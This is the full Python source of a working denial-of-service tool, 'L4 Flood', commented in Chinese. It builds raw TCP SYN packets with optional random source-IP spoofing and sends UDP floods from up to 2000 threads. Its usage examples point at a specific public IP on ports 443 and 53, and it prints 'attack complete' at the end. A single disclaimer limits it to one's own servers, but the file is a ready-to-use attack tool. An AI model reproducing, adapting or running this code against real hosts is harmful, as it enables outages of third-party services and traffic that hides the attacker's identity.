#!/usr/bin/env python3
"""
L4 Flood — TCP SYN + UDP 洪水攻击工具
macOS/Linux 适用，需要 sudo 运行 SYN 模式

用法:
  sudo python3 l4flood.py syn  104.21.14.128 443  1000  60
  sudo python3 l4flood.py udp  104.21.14.128 443  1000  60

仅用于测试自己拥有的服务器！
"""

import socket
import struct
import random
import threading
import time
import sys
import os
import signal
from concurrent.futures import ThreadPoolExecutor, as_completed

# ========== 常量 ==========
IFACE = "en0"  # 默认网卡（macOS 常用 en0，Linux 常用 eth0）

# ========== 校验和 ==========
def checksum(data: bytes) -> int:
    """16 位互联网校验和"""
    s = 0
    for i in range(0, len(data), 2):
        if i + 1 < len(data):
            w = (data[i] << 8) + data[i + 1]
        else:
            w = data[i] << 8
        s += w
    s = (s >> 16) + (s & 0xffff)
    s = ~s & 0xffff
    return s

# ========== TCP SYN 包构造 ==========
def build_syn_packet(src_ip: str, dst_ip: str, src_port: int, dst_port: int) -> bytes:
    """构造 TCP SYN 包（含 IP 头）"""
    # --- IP 头 (20 bytes) ---
    ip_ver = 4
    ip_ihl = 5
    ip_ver_ihl = (ip_ver << 4) + ip_ihl
    ip_tos = 0
    ip_tot_len = 40  # IP头(20) + TCP头(20)
    ip_id = random.randint(0, 65535)
    ip_frag_off = 0
    ip_ttl = random.randint(64, 255)
    ip_proto = socket.IPPROTO_TCP
    ip_check = 0
    ip_src = socket.inet_aton(src_ip)
    ip_dst = socket.inet_aton(dst_ip)

    ip_header = struct.pack('!BBHHHBBH4s4s',
        ip_ver_ihl, ip_tos, ip_tot_len, ip_id, ip_frag_off,
        ip_ttl, ip_proto, ip_check, ip_src, ip_dst)

    # IP 头校验和
    ip_check = checksum(ip_header)
    ip_header = struct.pack('!BBHHHBBH4s4s',
        ip_ver_ihl, ip_tos, ip_tot_len, ip_id, ip_frag_off,
        ip_ttl, ip_proto, ip_check, ip_src, ip_dst)

    # --- TCP 头 (20 bytes) ---
    tcp_seq = random.randint(0, 4294967295)
    tcp_ack_seq = 0
    tcp_doff = 5  # 数据偏移
    tcp_flags = 0x02  # SYN
    tcp_window = socket.htons(random.randint(1024, 65535))
    tcp_check = 0
    tcp_urg_ptr = 0

    tcp_header = struct.pack('!HHIIBBHHH',
        src_port, dst_port, tcp_seq, tcp_ack_seq,
        (tcp_doff << 4) + 0, tcp_flags, tcp_window,
        tcp_check, tcp_urg_ptr)

    # TCP 伪首部校验和
    pseudo = struct.pack('!4s4sBBH',
        ip_src, ip_dst, 0, socket.IPPROTO_TCP, 20)
    tcp_check = checksum(pseudo + tcp_header)

    tcp_header = struct.pack('!HHIIBBHHH',
        src_port, dst_port, tcp_seq, tcp_ack_seq,
        (tcp_doff << 4) + 0, tcp_flags, tcp_window,
        tcp_check, tcp_urg_ptr)

    return ip_header + tcp_header

# ========== 随机源 IP 生成 ==========
def rand_ip() -> str:
    """生成随机公网 IP（避免私有地址段）"""
    while True:
        a = random.randint(1, 255)
        if a == 10 or a == 127:
            continue
        if a == 172 and 16 <= random.randint(0, 31) <= 31:
            continue
        if a == 192 and random.randint(0, 255) == 168:
            continue
        b = random.randint(0, 255)
        c = random.randint(0, 255)
        d = random.randint(1, 254)
        return f"{a}.{b}.{c}.{d}"

# ========== 统计 ==========
class Stats:
    def __init__(self):
        self.lock = threading.Lock()
        self.sent = 0
        self.errors = 0
        self.start_time = 0

    def add(self, n=1):
        with self.lock:
            self.sent += n

    def add_error(self):
        with self.lock:
            self.errors += 1

    @property
    def total(self):
        with self.lock:
            return self.sent

    @property
    def elapsed(self):
        return time.monotonic() - self.start_time if self.start_time else 0

    def report(self):
        e = self.elapsed
        if e > 0:
            return f"[{e:6.1f}s] 发送: {self.sent:,} pkt | 速率: {self.sent/e:,.0f} pkt/s | 错误: {self.errors}"
        return ""

STATS = Stats()
STOP = threading.Event()

# ========== 速率限制器 (保护本地网络) ==========
class RateLimiter:
    """令牌桶速率限制，防止撑爆路由器"""
    def __init__(self, max_pps=0):
        self.max_pps = max_pps
        self.tokens = max_pps
        self.last_refill = time.monotonic()
        self.lock = threading.Lock()
    
    def consume(self, n=1):
        if self.max_pps <= 0:
            return  # 不限速
        with self.lock:
            now = time.monotonic()
            elapsed = now - self.last_refill
            self.tokens = min(self.max_pps, self.tokens + int(elapsed * self.max_pps))
            self.last_refill = now
            while self.tokens < n:
                sleep_time = (n - self.tokens) / self.max_pps
                if sleep_time > 0.001:
                    time.sleep(sleep_time)
                now = time.monotonic()
                elapsed = now - self.last_refill
                self.tokens = min(self.max_pps, self.tokens + int(elapsed * self.max_pps))
                self.last_refill = now
            self.tokens -= n

RATE_LIMIT = RateLimiter(0)  # 0 = 不限速

# ========== SYN Flood Worker ==========
def syn_worker(dst_ip: str, dst_port: int, spoof: bool):
    """持续发送 SYN 包"""
    sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
    # 减小发送缓冲以降低延迟
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 65536)

    batch = []
    while not STOP.is_set():
        try:
            src_ip = rand_ip() if spoof else _local_ip
            src_port = random.randint(1024, 65535)
            pkt = build_syn_packet(src_ip, dst_ip, src_port, dst_port)
            batch.append(pkt)

            # 批量发送提高效率
            if len(batch) >= 20:
                for p in batch:
                    sock.sendto(p, (dst_ip, 0))
                RATE_LIMIT.consume(len(batch))
                STATS.add(len(batch))
                batch.clear()
        except Exception:
            STATS.add_error()
            if batch:
                # 逐个重试
                for p in batch:
                    try:
                        sock.sendto(p, (dst_ip, 0))
                        STATS.add()
                    except Exception:
                        STATS.add_error()
                batch.clear()
            time.sleep(0.001)

    # 清理剩余
    for p in batch:
        try:
            sock.sendto(p, (dst_ip, 0))
            STATS.add()
        except Exception:
            STATS.add_error()

    sock.close()

# ========== UDP Flood Worker ==========
def udp_worker(dst_ip: str, dst_port: int, payload_size: int):
    """持续发送 UDP 包"""
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 65536)

    payload = random.randbytes(payload_size)
    batch = []
    addr = (dst_ip, dst_port)

    while not STOP.is_set():
        try:
            batch.append(payload)
            if len(batch) >= 50:
                for p in batch:
                    sock.sendto(p, addr)
                RATE_LIMIT.consume(len(batch))
                STATS.add(len(batch))
                payload = random.randbytes(payload_size)
                batch.clear()
        except Exception:
            STATS.add_error()
            if batch:
                for p in batch:
                    try:
                        sock.sendto(p, addr)
                        STATS.add()
                    except Exception:
                        STATS.add_error()
                batch.clear()
            time.sleep(0.001)

    for p in batch:
        try:
            sock.sendto(p, addr)
            STATS.add()
        except Exception:
            STATS.add_error()
    sock.close()

# ========== 获取本机 IP ==========
_local_ip = None

def get_local_ip():
    """获取本机出口 IP"""
    global _local_ip
    if _local_ip:
        return _local_ip
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        _local_ip = s.getsockname()[0]
        s.close()
    except Exception:
        _local_ip = "127.0.0.1"
    return _local_ip

# ========== 信号处理 ==========
def signal_handler(sig, frame):
    print("\n\n⏹ 正在停止...")
    STOP.set()

signal.signal(signal.SIGINT, signal_handler)
signal.signal(signal.SIGTERM, signal_handler)

# ========== 状态监控线程 ==========
def monitor_thread(duration: float):
    """每秒报告状态（同时输出可解析的 STATS 行供面板读取）"""
    while not STOP.is_set():
        time.sleep(1)
        s, e = STATS.sent, STATS.errors
        ela = STATS.elapsed
        rate = int(s / ela) if ela > 0 else 0
        print(f"\r[{ela:6.1f}s] 发送: {s:,} pkt | 速率: {rate:,} pkt/s | 错误: {e}", end="", flush=True, file=sys.stderr)
        # 可解析行
        print(f"\nSTATS: sent={s} errors={e} rate={rate}", flush=True)

# ========== 主函数 ==========
def main():
    if len(sys.argv) < 5:
        print(__doc__)
        print("\n参数:")
        print("  python3 l4flood.py <mode> <target_ip> <port> <threads> [duration] [--spoof] [--pps=N]")
        print()
        print("示例:")
        print("  sudo python3 l4flood.py syn  104.21.14.128 443  500  120")
        print("  sudo python3 l4flood.py syn  104.21.14.128 443  500  120 --spoof --pps=100000")
        print("  sudo python3 l4flood.py udp  104.21.14.128 443  500  120")
        print("  sudo python3 l4flood.py udp  104.21.14.128 53   500  120 --pps=50000")
        print()
        print("--pps=N: 限制每秒发包数 (保护本地宽带不被撑爆)")
        print("         线程>100时默认自动限制50000 pps")
        print()
        print("模式: syn = TCP SYN Flood (需 root), udp = UDP Flood")
        print("--spoof: 伪造随机源IP (SYN模式，默认用本机IP)")
        print()
        print("⚠️  仅用于测试自己拥有的服务器！")
        sys.exit(1)

    mode = sys.argv[1].lower()
    target = sys.argv[2]
    port = int(sys.argv[3])
    threads = min(int(sys.argv[4]), 2000)
    duration = float(sys.argv[5]) if len(sys.argv) >= 6 else 60
    spoof = "--spoof" in sys.argv
    # 解析 --pps 限速参数
    pps = 0
    for a in sys.argv:
        if a.startswith("--pps="):
            pps = int(a.split("=")[1])
    # 自动保护：线程>100且未指定pps时，自动限制50000 pps
    if pps == 0 and threads > 100:
        pps = 50000
        print(f"  ⚠️  自动限速: {pps:,} pkt/s (保护本地网络，用 --pps=N 自定义)")
    RATE_LIMIT.max_pps = pps

    # 解析目标 IP
    try:
        socket.inet_aton(target)
    except Exception:
        try:
            target = socket.gethostbyname(target)
        except Exception:
            print(f"❌ 无法解析目标: {target}")
            sys.exit(1)

    if mode not in ("syn", "udp"):
        print(f"❌ 未知模式: {mode}，请使用 syn 或 udp")
        sys.exit(1)

    # 检查 root
    if mode == "syn" and os.geteuid() != 0:
        print("❌ SYN Flood 需要 root 权限，请用 sudo 运行")
        sys.exit(1)

    print(f"""
╔══════════════════════════════════════════╗
║       ⚡ L4 Flood — {mode.upper()} 模式        ║
╠══════════════════════════════════════════╣
║  目标: {target}:{port}
║  线程: {threads}
║  时长: {duration}s
║  {'源IP: 随机伪造' if spoof else f'源IP: {get_local_ip()}'}
║  模式: {'TCP SYN Flood' if mode == 'syn' else 'UDP Flood'}
╚══════════════════════════════════════════╝
""")

    STATS.start_time = time.monotonic()
    deadline = time.monotonic() + duration

    # 启动监控
    mon = threading.Thread(target=monitor_thread, args=(duration,), daemon=True)
    mon.start()

    # 启动工作线程
    workers = []
    worker_fn = syn_worker if mode == "syn" else udp_worker

    print(f"  启动 {threads} 个线程...")
    for i in range(threads):
        if mode == "syn":
            t = threading.Thread(target=worker_fn, args=(target, port, spoof), daemon=True)
        else:
            t = threading.Thread(target=worker_fn, args=(target, port, random.randint(256, 1400)), daemon=True)
        t.start()
        workers.append(t)

    # 等待超时
    try:
        while time.monotonic() < deadline and not STOP.is_set():
            time.sleep(0.5)
    except KeyboardInterrupt:
        pass

    STOP.set()

    # 等待所有线程结束
    print("\n\n  等待线程退出...")
    for t in workers:
        t.join(timeout=2)

    elapsed = STATS.elapsed
    print(f"""
═══════════════════════════════════════════
  攻击完成！
  总发包:   {STATS.total:,} 包
  总错误:   {STATS.errors:,}
  总耗时:   {elapsed:.1f}s
  平均速率: {STATS.total/elapsed:,.0f} pkt/s
═══════════════════════════════════════════
""")

if __name__ == "__main__":
    main()
